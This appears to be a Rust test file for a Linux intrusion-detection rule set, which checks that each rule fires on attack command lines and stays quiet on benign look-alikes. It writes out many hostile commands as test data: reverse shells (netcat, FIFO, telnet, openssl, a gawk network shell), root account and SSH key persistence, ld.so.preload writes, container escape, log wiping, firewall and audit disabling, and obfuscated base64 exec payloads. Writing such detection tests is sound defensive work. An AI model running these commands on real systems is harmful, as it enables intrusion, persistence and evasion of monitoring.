// SPDX-License-Identifier: Apache-2.0
//! The phase 1C baseline rules: one attack and look-alikes per rule.
mod common;
use common::*;

use ActionKind::{FreezeProcess as F, KillProcessTree as K, Notify as N};

enum At {
    /// Child of nginx (tier 1 server, service cgroup), server profile.
    Nginx,
    /// Child of php-fpm (tier 2 server), server profile.
    PhpFpm,
    /// Child of a non-server program in a service cgroup, server profile.
    Service,
    /// Shell in a terminal, desktop profile.
    Desktop,
    /// Shell in an SSH session, server profile.
    Ssh,
    /// No parent known, server profile, uid 0.
    Root,
}

fn run(at: At, path: &str, argv: &[&str]) -> Vec<Finding> {
    run_img(at, image(path, 900), argv)
}

fn run_img(at: At, img: Image, argv: &[&str]) -> Vec<Finding> {
    match at {
        At::Nginx => {
            let mut w = World::new(Profile::Server);
            nginx(&mut w);
            let cg = w.service_cg;
            exec_img(&mut w, 11, 10, img, argv, cg)
        }
        At::PhpFpm => {
            let mut w = World::new(Profile::Server);
            snap(&mut w, 10, 1, "/usr/sbin/php-fpm8.2", &["php-fpm: pool www"], USER_CG);
            exec_img(&mut w, 11, 10, img, argv, USER_CG)
        }
        At::Service => {
            let mut w = World::new(Profile::Server);
            let cg = w.service_cg;
            snap(&mut w, 40, 1, "/usr/bin/backup-tool", &["backup-tool"], cg);
            exec_img(&mut w, 41, 40, img, argv, cg)
        }
        At::Desktop => {
            let mut w = World::new(Profile::Desktop);
            terminal(&mut w);
            exec_img(&mut w, 30, 21, img, argv, USER_CG)
        }
        At::Ssh => {
            let mut w = World::new(Profile::Server);
            snap(&mut w, 1, 0, "/usr/lib/systemd/systemd", &["/sbin/init"], USER_CG);
            snap(&mut w, 20, 1, "/usr/lib/openssh/sshd-session", &["sshd-session: u@pts/0"], USER_CG);
            snap(&mut w, 21, 20, "/usr/bin/bash", &["-bash"], USER_CG);
            exec_img(&mut w, 30, 21, img, argv, USER_CG)
        }
        At::Root => {
            let mut w = World::new(Profile::Server);
            let mut e = ev(k(50), USER_CG, EventKind::Exec(ExecEvent {
                filename: img.path.clone(),
                image: img,
                interpreter: None,
                argv: argv.iter().map(|s| s.to_string()).collect(),
                argv_truncated: false,
                parent: k(49),
                verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        }));
            e.process.uid = 0;
            w.run(e)
        }
    }
}

#[track_caller]
fn fires(f: &[Finding], id: &str, sev: Severity, acts: &[ActionKind]) {
    let r = rule(f, id).unwrap_or_else(|| panic!("{id} did not fire; got {:?}", f.iter().map(|x| x.rule_id).collect::<Vec<_>>()));
    assert_eq!((r.severity, actions(r).as_slice()), (sev, acts), "{id}");
}

#[track_caller]
fn quiet(f: &[Finding], id: &str) {
    assert!(rule(f, id).is_none(), "{id} fired: {:?}", rule(f, id).map(|r| &r.evidence));
}

#[test]
fn shipped_set_has_thirty_rules_with_both_titles() {
    let s = RuleSet::default();
    assert!(s.rules().len() >= 30, "{}", s.rules().len());
    for r in s.rules() {
        assert!(!r.title.0.is_empty() && !r.title.1.is_empty(), "{}", r.id);
        assert_ne!(r.title.0, r.title.1, "{} needs a Turkish title", r.id);
    }
}

#[test]
fn fifo_reverse_shell() {
    let id = "fifo_reverse_shell";
    fires(&run(At::Desktop, "/bin/sh", &["sh", "-c", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4242 >/tmp/f"]), id, Severity::Critical, &[F, K]);
    fires(&run(At::Nginx, "/bin/bash", &["bash", "-c", "mknod /tmp/p p && telnet 10.0.0.1 80 0</tmp/p | bash 1>/tmp/p"]), id, Severity::Critical, &[F, K]);
    quiet(&run(At::Desktop, "/bin/sh", &["sh", "-c", "mkfifo /tmp/pipe; cat /tmp/pipe | gzip > out.gz"]), id);
    quiet(&run(At::Desktop, "/usr/bin/mkfifo", &["mkfifo", "/tmp/f"]), id);
}

#[test]
fn pipe_reverse_shell() {
    let id = "pipe_reverse_shell";
    fires(&run(At::Desktop, "/bin/sh", &["sh", "-c", "telnet 10.0.0.1 4444 | /bin/bash | telnet 10.0.0.1 4445"]), id, Severity::Critical, &[F, K]);
    fires(&run(At::Desktop, "/bin/sh", &["sh", "-c", "openssl s_client -quiet -connect 10.0.0.1:443 | /bin/sh 2>&1 | openssl s_client -quiet -connect 10.0.0.1:444"]), id, Severity::Critical, &[F, K]);
    fires(&run(At::Desktop, "/bin/sh", &["sh", "-c", "nc 10.0.0.1 4444 | sh"]), id, Severity::Critical, &[F, K]);
    quiet(&run(At::Desktop, "/bin/sh", &["sh", "-c", "openssl s_client -connect example.com:443 </dev/null | grep subject"]), id);
    quiet(&run(At::Desktop, "/bin/sh", &["sh", "-c", "curl -s https://x/telnet.txt | less"]), id);
}

#[test]
fn awk_network_shell() {
    let id = "awk_network_shell";
    let payload = "BEGIN {s = \"/inet/tcp/0/10.0.0.1/4242\"; while(42) { do{ printf \"shell>\" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != \"exit\") close(s); }}";
    fires(&run(At::Desktop, "/usr/bin/gawk", &["awk", payload]), id, Severity::Critical, &[F, K]);
    quiet(&run(At::Desktop, "/usr/bin/gawk", &["awk", "{print $1}"]), id);
    quiet(&run(At::Desktop, "/usr/bin/grep", &["grep", "/inet/tcp/", "notes.txt"]), id);
}

#[test]
fn kernel_thread_masquerade() {
    let id = "kernel_thread_masquerade";
    fires(&run(At::Desktop, "/tmp/.x/k", &["[kworker/0:2]"]), id, Severity::Critical, &[F, K]);
    quiet(&run(At::Desktop, "/usr/bin/[", &["[", "-f", "/etc/passwd", "]"]), id);
    quiet(&run(At::Desktop, "/usr/bin/echo", &["echo", "[x]"]), id);
}

#[test]
fn setuid_empty_argv() {
    let id = "setuid_empty_argv";
    fires(&run(At::Desktop, "/usr/bin/pkexec", &[""]), id, Severity::Critical, &[F]);
    fires(&run(At::Desktop, "/usr/bin/pkexec", &[]), id, Severity::Critical, &[F]);
    quiet(&run(At::Desktop, "/usr/bin/pkexec", &["pkexec", "true"]), id);
    quiet(&run(At::Desktop, "/usr/bin/true", &[""]), id);
}

#[test]
fn tty_upgrade_by_server() {
    let id = "tty_upgrade_by_server";
    fires(&run(At::PhpFpm, "/usr/bin/python3.11", &["python3", "-c", "import pty; pty.spawn(\"/bin/bash\")"]), id, Severity::High, &[F]);
    fires(&run(At::PhpFpm, "/usr/bin/script", &["script", "-qc", "/bin/bash", "/dev/null"]), id, Severity::High, &[F]);
    quiet(&run(At::Desktop, "/usr/bin/python3.11", &["python3", "-c", "import pty; pty.spawn(\"/bin/bash\")"]), id);
    quiet(&run(At::PhpFpm, "/usr/bin/script", &["script", "typescript"]), id);
}

#[test]
fn server_runs_tool() {
    let id = "server_runs_tool";
    fires(&run(At::Nginx, "/usr/bin/id", &["id"]), id, Severity::High, &[F]);
    fires(&run(At::Nginx, "/usr/bin/python3.12", &["python3", "-c", "print(1)"]), id, Severity::High, &[F]);
    fires(&run(At::Nginx, "/usr/bin/wget", &["wget", "http://x/a"]), id, Severity::High, &[F]);
    quiet(&run(At::Nginx, "/usr/sbin/nginx", &["nginx"]), id);
    quiet(&run(At::PhpFpm, "/usr/bin/convert", &["convert", "a.png", "b.jpg"]), id);
    quiet(&run(At::Desktop, "/usr/bin/id", &["id"]), id);
}

#[test]
fn privilege_escalation_from_server() {
    let id = "privilege_escalation_from_server";
    fires(&run(At::Nginx, "/usr/bin/sudo", &["sudo", "-n", "id"]), id, Severity::Critical, &[F]);
    fires(&run(At::PhpFpm, "/usr/bin/su", &["su", "-"]), id, Severity::Critical, &[F]);
    quiet(&run(At::Ssh, "/usr/bin/sudo", &["sudo", "-i"]), id);
}

#[test]
fn account_change_by_server() {
    let id = "account_change_by_server";
    fires(&run(At::Nginx, "/usr/sbin/useradd", &["useradd", "-m", "x"]), id, Severity::Critical, &[F]);
    fires(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "echo 'x:x:0:0::/:/bin/sh' >> /etc/passwd"]), id, Severity::Critical, &[F]);
    quiet(&run(At::Ssh, "/usr/sbin/useradd", &["useradd", "-m", "x"]), id);
    quiet(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "grep www /etc/passwd"]), id);
}

#[test]
fn ssh_key_added_by_server() {
    let id = "ssh_key_added_by_server";
    fires(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys"]), id, Severity::Critical, &[F]);
    quiet(&run(At::Ssh, "/bin/sh", &["sh", "-c", "echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys"]), id);
}

#[test]
fn persistence_by_server() {
    let id = "persistence_by_server";
    fires(&run(At::PhpFpm, "/usr/bin/crontab", &["crontab", "/tmp/c"]), id, Severity::Critical, &[F]);
    fires(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "echo '* * * * * root sh /tmp/x' > /etc/cron.d/x"]), id, Severity::Critical, &[F]);
    fires(&run(At::Nginx, "/bin/sh", &["sh", "-c", "cp /tmp/x.service /etc/systemd/system/ && systemctl enable x"]), id, Severity::Critical, &[F]);
    quiet(&run(At::Ssh, "/usr/bin/crontab", &["crontab", "-e"]), id);
    quiet(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "php artisan schedule:run"]), id);
}

#[test]
fn ld_preload_write() {
    let id = "ld_preload_write";
    fires(&run(At::Desktop, "/bin/sh", &["sh", "-c", "echo /tmp/x.so > /etc/ld.so.preload"]), id, Severity::High, &[F]);
    fires(&run(At::Root, "/usr/bin/cp", &["cp", "/tmp/l", "/etc/ld.so.preload"]), id, Severity::High, &[F]);
    fires(&run(At::Root, "/usr/bin/tee", &["tee", "-a", "/etc/ld.so.preload"]), id, Severity::High, &[F]);
    quiet(&run(At::Desktop, "/usr/bin/cat", &["cat", "/etc/ld.so.preload"]), id);
    quiet(&run(At::Root, "/usr/bin/cp", &["cp", "/etc/ld.so.preload", "/root/backup"]), id);
}

#[test]
fn kernel_module_from_temp() {
    let id = "kernel_module_from_temp";
    fires(&run(At::Root, "/usr/bin/kmod", &["insmod", "/tmp/rk.ko"]), id, Severity::High, &[F]);
    fires(&run(At::Root, "/usr/sbin/insmod", &["insmod", "/dev/shm/x.ko"]), id, Severity::High, &[F]);
    quiet(&run(At::Root, "/usr/bin/kmod", &["modprobe", "vfat"]), id);
    quiet(&run(At::Root, "/usr/bin/kmod", &["insmod", "/lib/modules/6.1/extra/x.ko"]), id);
}

#[test]
fn setuid_in_temp() {
    let id = "setuid_in_temp";
    for mode in ["u+s", "+s", "g+s", "4755", "2755", "a+rxs"] {
        fires(&run(At::Root, "/usr/bin/chmod", &["chmod", mode, "/tmp/bash"]), id, Severity::High, &[F]);
    }
    fires(&run(At::Root, "/bin/chmod", &["chmod", "4755", "/home/u/.x"]), id, Severity::High, &[F]);
    quiet(&run(At::Root, "/usr/bin/chmod", &["chmod", "755", "/tmp/x"]), id);
    quiet(&run(At::Root, "/usr/bin/chmod", &["chmod", "1777", "/tmp/shared"]), id);
    quiet(&run(At::Root, "/usr/bin/chmod", &["chmod", "u+s", "/usr/local/bin/helper"]), id);
}

#[test]
fn crypto_miner_args() {
    let id = "crypto_miner_args";
    fires(&run(At::Service, "/var/tmp/.k/kswapd", &["kswapd", "-o", "stratum+tcp://pool.example:3333", "-u", "x"]), id, Severity::High, &[F]);
    fires(&run(At::Ssh, "/opt/xmrig/xmrig", &["xmrig"]), id, Severity::High, &[F]);
    fires(&run(At::Desktop, "/opt/xmrig/xmrig", &["xmrig", "--url", "stratum+ssl://p:443"]), id, Severity::High, &[N]);
    quiet(&run(At::Desktop, "/usr/bin/curl", &["curl", "https://stratum.example/docs"]), id);
}

#[test]
fn base64_pipe_shell() {
    let id = "base64_pipe_shell";
    fires(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "echo aWQK | base64 -d | sh"]), id, Severity::High, &[F]);
    fires(&run(At::Service, "/bin/bash", &["bash", "-c", "eval \"$(echo aWQK | base64 --decode)\""]), id, Severity::High, &[F]);
    quiet(&run(At::Desktop, "/bin/sh", &["sh", "-c", "echo aWQK | base64 -d | sh"]), id);
    quiet(&run(At::Service, "/bin/sh", &["sh", "-c", "base64 -d key.b64 > key.bin"]), id);
}

#[test]
fn container_escape_nsenter() {
    let id = "container_escape_nsenter";
    fires(&run_img(At::Root, foreign(image("/usr/bin/nsenter", 5)), &["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "-p", "sh"]), id, Severity::Critical, &[F]);
    fires(&run_img(At::Root, foreign(image("/usr/bin/nsenter", 5)), &["nsenter", "--target=1", "--all"]), id, Severity::Critical, &[F]);
    quiet(&run(At::Root, "/usr/bin/nsenter", &["nsenter", "-t", "1", "-m"]), id);
    quiet(&run_img(At::Root, foreign(image("/usr/bin/nsenter", 5)), &["nsenter", "-t", "123", "-n"]), id);
}

#[test]
fn temp_binary_connects_out() {
    let id = "temp_binary_connects_out";
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    snap(&mut w, 11, 10, "/tmp/x", &["x"], USER_CG);
    fires(&net(&mut w, 11, false, "203.0.113.9", 443), id, Severity::High, &[F, ActionKind::BlockAddr]);
    quiet(&net(&mut w, 11, false, "10.0.0.9", 443), id);
    let mut w = World::new(Profile::Desktop);
    snap(&mut w, 11, 1, "/tmp/x", &["x"], USER_CG);
    fires(&net(&mut w, 11, false, "203.0.113.9", 443), id, Severity::High, &[N]);
    snap(&mut w, 12, 1, "/tmp/go-build123/b001/x.test", &["x.test"], USER_CG);
    quiet(&net(&mut w, 12, false, "203.0.113.9", 443), id);
    terminal(&mut w);
    snap(&mut w, 31, 21, "/tmp/rustup-init", &["rustup-init"], USER_CG);
    quiet(&net(&mut w, 31, false, "203.0.113.9", 443), id);
}

#[test]
fn netcat_listener() {
    let id = "netcat_listener";
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    snap(&mut w, 11, 10, "/usr/bin/nc.openbsd", &["nc", "-lvp", "4444"], USER_CG);
    let f = listen(&mut w, 11, "0.0.0.0", 4444);
    fires(&f, id, Severity::High, &[F]);
    assert!(rule(&f, id).unwrap().ports.contains(&(Proto::Tcp, 4444)));
    quiet(&listen(&mut w, 11, "127.0.0.1", 4445), id);
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    snap(&mut w, 30, 21, "/usr/bin/nc", &["nc", "-l", "9000"], USER_CG);
    quiet(&listen(&mut w, 30, "0.0.0.0", 9000), id);
}

#[test]
fn history_tampering() {
    let id = "history_tampering";
    fires(&run(At::Ssh, "/usr/bin/rm", &["rm", "-f", "/root/.bash_history"]), id, Severity::Medium, &[N]);
    fires(&run(At::Ssh, "/usr/bin/ln", &["ln", "-sf", "/dev/null", "/home/u/.zsh_history"]), id, Severity::Medium, &[N]);
    fires(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "unset HISTFILE; id"]), id, Severity::Medium, &[N]);
    assert!(rule(&run(At::Ssh, "/usr/bin/shred", &["shred", "-u", ".bash_history"]), id).unwrap().second_signal);
    quiet(&run(At::Ssh, "/usr/bin/cat", &["cat", "/root/.bash_history"]), id);
    quiet(&run(At::Ssh, "/usr/bin/rm", &["rm", "notes.txt"]), id);
}

#[test]
fn log_tampering() {
    let id = "log_tampering";
    fires(&run(At::Root, "/usr/bin/shred", &["shred", "-u", "/var/log/wtmp"]), id, Severity::Medium, &[N]);
    fires(&run(At::Root, "/usr/bin/truncate", &["truncate", "-s", "0", "/var/log/auth.log"]), id, Severity::Medium, &[N]);
    fires(&run(At::PhpFpm, "/bin/sh", &["sh", "-c", "cat /dev/null > /var/log/lastlog"]), id, Severity::Medium, &[N]);
    quiet(&run(At::Root, "/usr/bin/rm", &["rm", "/var/log/nginx/access.log.5.gz"]), id);
    quiet(&run(At::Root, "/usr/bin/journalctl", &["journalctl", "--vacuum-time=2weeks"]), id);
    quiet(&run(At::Root, "/usr/bin/last", &["last", "-f", "/var/log/wtmp"]), id);
}

#[test]
fn defense_evasion() {
    let id = "defense_evasion";
    for (path, argv) in [
        ("/usr/sbin/xtables-nft-multi", &["iptables", "-F"][..]),
        ("/usr/sbin/nft", &["nft", "flush", "ruleset"][..]),
        ("/usr/sbin/nft", &["nft", "delete", "table", "inet", "vigil"][..]),
        ("/usr/bin/systemctl", &["systemctl", "stop", "auditd"][..]),
        ("/usr/bin/systemctl", &["systemctl", "disable", "--now", "vigil-core.service"][..]),
        ("/usr/sbin/setenforce", &["setenforce", "0"][..]),
        ("/usr/sbin/ufw", &["ufw", "disable"][..]),
        ("/usr/sbin/auditctl", &["auditctl", "-e", "0"][..]),
    ] {
        fires(&run(At::Root, path, argv), id, Severity::Medium, &[N]);
    }
    quiet(&run(At::Root, "/usr/bin/systemctl", &["systemctl", "restart", "nginx"]), id);
    quiet(&run(At::Root, "/usr/bin/systemctl", &["systemctl", "stop", "nginx"]), id);
    quiet(&run(At::Root, "/usr/sbin/nft", &["nft", "list", "ruleset"]), id);
    quiet(&run(At::Root, "/usr/sbin/setenforce", &["setenforce", "1"]), id);
}

#[test]
fn hidden_temp_exec() {
    let id = "hidden_temp_exec";
    fires(&run(At::Desktop, "/tmp/.ICE-unix/x", &["x"]), id, Severity::Medium, &[N]);
    fires(&run(At::Desktop, "/dev/shm/.k", &["k"]), id, Severity::Medium, &[N]);
    quiet(&run(At::Desktop, "/tmp/.mount_App/usr/bin/app", &["app"]), id);
    quiet(&run(At::Desktop, "/tmp/build/x", &["x"]), id);
    quiet(&run(At::Desktop, "/home/u/.local/bin/x", &["x"]), id);
}

#[test]
fn ordinary_desktop_and_admin_work_is_quiet() {
    // The kinds of commands people type all day must not produce findings.
    let cmds: &[(&str, &[&str])] = &[
        ("/usr/bin/git", &["git", "commit", "-m", "x"]),
        ("/usr/bin/python3.12", &["python3", "-m", "http.server"]),
        ("/bin/sh", &["sh", "-c", "curl -fsSL https://sh.rustup.rs | sh"]),
        ("/usr/bin/sudo", &["sudo", "pacman", "-Syu"]),
        ("/usr/bin/systemctl", &["systemctl", "--user", "restart", "pipewire"]),
        ("/usr/bin/chmod", &["chmod", "+x", "/tmp/install.sh"]),
        ("/usr/bin/gawk", &["awk", "-F:", "{print $1}", "/etc/passwd"]),
        ("/usr/bin/ssh", &["ssh", "-L", "8080:localhost:80", "host"]),
        ("/usr/bin/base64", &["base64", "-d", "file"]),
        ("/usr/bin/crontab", &["crontab", "-l"]),
    ];
    for (path, argv) in cmds {
        let f = run(At::Desktop, path, argv);
        assert!(f.is_empty(), "{argv:?}: {:?}", f.iter().map(|x| x.rule_id).collect::<Vec<_>>());
        let f = run(At::Ssh, path, argv);
        assert!(f.is_empty(), "ssh {argv:?}: {:?}", f.iter().map(|x| x.rule_id).collect::<Vec<_>>());
    }
}

/// Rough cost of the whole rule set per exec (cargo test --release -- --ignored --nocapture).
#[test]
#[ignore]
fn cost_per_exec() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    let cg = w.service_cg;
    let n = 20_000u32;
    let t = std::time::Instant::now();
    for i in 0..n {
        exec(&mut w, 100 + i, 10, "/usr/bin/sh", &["sh", "-c", "for f in *.log; do gzip -9 \"$f\" && mv \"$f.gz\" /var/backups/; done"], cg);
    }
    let per = t.elapsed() / n;
    println!("{per:?} per exec below a server, every exec a finding (two events each)");
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    let t = std::time::Instant::now();
    for i in 0..n {
        exec(&mut w, 100 + i, 21, "/usr/bin/cc1", &["cc1", "-quiet", "-I", "/usr/include", "main.c", "-o", "/tmp/ccXYZ.s"], USER_CG);
    }
    println!("{:?} per ordinary exec (two events each)", t.elapsed() / n);
    // A make recipe line: `sh -c` with a 1 KiB script, in a terminal.
    let line = format!("cd build && gcc {} -c main.c -o main.o && echo done", "-I/usr/include/some/long/path ".repeat(32));
    let t = std::time::Instant::now();
    for i in 0..n {
        exec(&mut w, 30_000 + i, 21, "/bin/sh", &["sh", "-c", &line], USER_CG);
    }
    println!("{:?} per `sh -c` exec with a {} byte script (two events each)", t.elapsed() / n, line.len());
}

#[test]
fn start_added_by_service() {
    let id = "start_added_by_service";
    for (path, argv) in [
        ("/usr/bin/crontab", &["crontab", "-"][..]),
        ("/usr/bin/crontab", &["crontab", "-u", "www", "/tmp/c"]),
        ("/usr/bin/at", &["at", "now", "+", "1", "hour"]),
        ("/usr/bin/systemctl", &["systemctl", "enable", "--now", "x.service"]),
    ] {
        fires(&run(At::Service, path, argv), id, Severity::Medium, &[N]);
        quiet(&run(At::Ssh, path, argv), id);
    }
    for argv in [&["crontab", "-l"][..], &["crontab", "-r"], &["crontab", "-u", "www", "-l"]] {
        quiet(&run(At::Service, "/usr/bin/crontab", argv), id);
    }
    quiet(&run(At::Service, "/usr/bin/systemctl", &["systemctl", "restart", "x.service"]), id);
}

#[test]
fn tunnel_by_service() {
    let id = "tunnel_by_service";
    let ssh = "/usr/bin/ssh";
    for argv in [
        &["ssh", "-N", "-R", "2222:localhost:22", "x@203.0.113.9"][..],
        &["ssh", "-fNR", "9000", "x@203.0.113.9"],
        &["ssh", "-p", "443", "-o", "StrictHostKeyChecking=no", "-D1080", "x@203.0.113.9"],
        &["ssh", "-o", "RemoteForward=2222 localhost:22", "x@203.0.113.9"],
        &["ssh", "x@203.0.113.9", "-N", "-R", "2222:localhost:22"],
    ] {
        fires(&run(At::Service, ssh, argv), id, Severity::Medium, &[N]);
        quiet(&run(At::Ssh, ssh, argv), id);
    }
    for exe in ["/opt/x/chisel", "/var/www/frpc", "/usr/local/bin/ngrok"] {
        fires(&run(At::Service, exe, &["x", "client"]), id, Severity::Medium, &[N]);
    }
    for argv in [
        &["ssh", "backup@203.0.113.9", "ls", "-R", "/srv"][..],
        &["ssh", "-i", "/etc/k", "-oBatchMode=yes", "backup@203.0.113.9", "grep", "-R", "x"],
        &["ssh", "-L", "5432:localhost:5432", "x@203.0.113.9"],
        &["ssh", "-E", "/var/log/Rsync", "x@203.0.113.9", "true"],
    ] {
        quiet(&run(At::Service, ssh, argv), id);
    }
}

#[test]
fn looking_for_a_way_to_root() {
    let id = "searching_for_root";
    for (exe, argv) in [
        ("/usr/bin/find", &["find", "/", "-perm", "-4000", "-type", "f"][..]),
        ("/usr/bin/find", &["find", "/", "-perm", "-u=s"]),
        ("/usr/bin/find", &["find", "/", "-type", "f", "-perm", "/6000", "-ls"]),
        ("/usr/sbin/getcap", &["getcap", "-r", "/"]),
        ("/usr/bin/sudo", &["sudo", "-l"]),
        ("/usr/bin/sudo", &["sudo", "-n", "-l"]),
    ] {
        fires(&run(At::Service, exe, argv), id, Severity::Medium, &[N]);
        quiet(&run(At::Ssh, exe, argv), id);
    }
    for (exe, argv) in [
        ("/usr/bin/find", &["find", "/srv", "-perm", "644", "-name", "x4000"][..]),
        ("/usr/bin/find", &["find", "/srv", "-perm", "-g=w"]),
        ("/usr/bin/sudo", &["sudo", "-u", "postgres", "psql", "-l"]),
        ("/usr/sbin/getcap", &["getcap", "/usr/bin/ping"]),
    ] {
        quiet(&run(At::Service, exe, argv), id);
    }
}

#[test]
fn scripts_and_hidden_programs_a_service_runs() {
    let id = "temp_script_by_service";
    for (exe, argv) in [("/bin/sh", &["sh", "/tmp/.u12"][..]), ("/usr/bin/bash", &["bash", "-x", "/dev/shm/a.sh", "arg"]), ("/usr/bin/python3.13", &["python3", "/var/tmp/x.py"])] {
        fires(&run(At::Service, exe, argv), id, Severity::Medium, &[N]);
        fires(&run(At::PhpFpm, exe, argv), id, Severity::Medium, &[N]);
        quiet(&run(At::Ssh, exe, argv), id);
        quiet(&run(At::Desktop, exe, argv), id);
    }
    for (exe, argv) in [("/bin/sh", &["sh", "-c", "ls /tmp/x"][..]), ("/usr/bin/python3.13", &["python3", "/opt/app/x.py", "/tmp/out"]), ("/usr/bin/cat", &["cat", "/tmp/x"])] {
        quiet(&run(At::Service, exe, argv), id);
    }
    let id = "hidden_program";
    for exe in ["/home/u/.u12", "/home/u/.cache/.x/.upd", "/var/lib/app/.k", "/opt/.x"] {
        fires(&run(At::Service, exe, &["x"]), id, Severity::Medium, &[N]);
        fires(&run(At::Desktop, exe, &["x"]), id, Severity::Medium, &[N]);
    }
    // Hidden directories are where users' programs live.
    for exe in ["/home/u/.local/bin/x", "/home/u/.cargo/bin/rg", "/nix/store/abc-x/bin/.x-wrapped", "/usr/bin/.x"] {
        quiet(&run(At::Desktop, exe, &["x"]), id);
    }
}

#[test]
fn files_read_past_the_file_system() {
    let id = "files_read_from_disk";
    for (exe, argv) in [
        ("/usr/sbin/debugfs", &["debugfs", "-R", "cat /etc/shadow", "/dev/sda1"][..]),
        ("/usr/sbin/debugfs", &["debugfs", "-R", "dump <1234> /tmp/x", "/dev/sda1"]),
        ("/usr/bin/btrfs", &["btrfs", "restore", "/dev/sda2", "/tmp/r"]),
    ] {
        fires(&run(At::Service, exe, argv), id, Severity::Medium, &[N]);
        fires(&run(At::Root, exe, argv), id, Severity::Medium, &[N]);
    }
    for (exe, argv) in [("/usr/sbin/debugfs", &["debugfs", "-R", "stats", "/dev/sda1"][..]), ("/usr/bin/btrfs", &["btrfs", "subvolume", "list", "/"])] {
        quiet(&run(At::Root, exe, argv), id);
    }
}

#[test]
fn hidden_inline_code() {
    let id = "hidden_inline_code";
    // Put together here: this file must not look like malware itself.
    let (run_it, open_it) = (["ex", "ec("].concat(), ["ev", "al("].concat());
    let x = "aW1wb3J0IG9zO29zLnN5c3RlbSgnaWQnKQ".repeat(2);
    for (exe, flag, code) in [
        ("/usr/bin/python3.13", "-c", format!("import base64;{run_it}base64.b64decode('{x}'))")),
        ("/usr/bin/python3", "-c", format!("import zlib,base64;{run_it}zlib.decompress(base64.b64decode(b'{x}')))")),
        ("/usr/bin/python3", "-c", format!("{run_it}bytes.fromhex('{x}'))")),
        ("/usr/bin/perl", "-e", format!("use MIME::Base64;{open_it}decode_base64('{x}'))")),
        ("/usr/bin/php8.4", "-r", format!("{open_it}gzinflate(base64_decode('{x}')));")),
        ("/usr/bin/node", "-e", format!("{open_it}Buffer.from('{x}','base64').toString())")),
        ("/usr/bin/node", "-e", format!("{open_it}atob('{x}'))")),
        ("/usr/bin/node", "-e", format!("{open_it}Buffer.from('{}','base64').toString())", x.repeat(9))),
    ] {
        for at in [At::Service, At::Desktop] {
            fires(&run(at, exe, &["x", flag, &code]), id, Severity::Medium, &[N]);
        }
    }
    for (exe, flag, code) in [
        ("/usr/bin/python3", "-c", "import base64,sys;sys.stdout.buffer.write(base64.b64decode(sys.stdin.read()))".to_string()),
        ("/usr/bin/python3", "-c", format!("{run_it}open('x').read())")),
        ("/usr/bin/node", "-e", "console.log(Buffer.from('aGk=','base64').toString())".into()),
        ("/usr/bin/grep", "-r", format!("{run_it}base64.b64decode('{x}'))")),
    ] {
        quiet(&run(At::Service, exe, &["x", flag, &code]), id);
    }
}

#[test]
fn a_program_started_through_its_loader() {
    let id = "exec_from_tmp_by_service";
    let ld = "/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2";
    fires(&run(At::Service, ld, &["/lib64/ld-linux-x86-64.so.2", "/tmp/.t"]), id, Severity::High, &[F]);
    quiet(&run(At::Service, ld, &["/lib64/ld-linux-x86-64.so.2", "--list", "/usr/bin/true"]), id);
    quiet(&run(At::Ssh, ld, &["/lib64/ld-linux-x86-64.so.2", "/tmp/t"]), id);
}

#[test]
fn the_journal_is_a_log_too() {
    let id = "log_tampering";
    fires(&run(At::Root, "/usr/bin/journalctl", &["journalctl", "--rotate", "--vacuum-time=1s"]), id, Severity::Medium, &[N]);
    fires(&run(At::Root, "/usr/bin/rm", &["rm", "-rf", "/var/log/journal"]), id, Severity::Medium, &[N]);
    quiet(&run(At::Root, "/usr/bin/journalctl", &["journalctl", "--vacuum-size=500M"]), id);
}
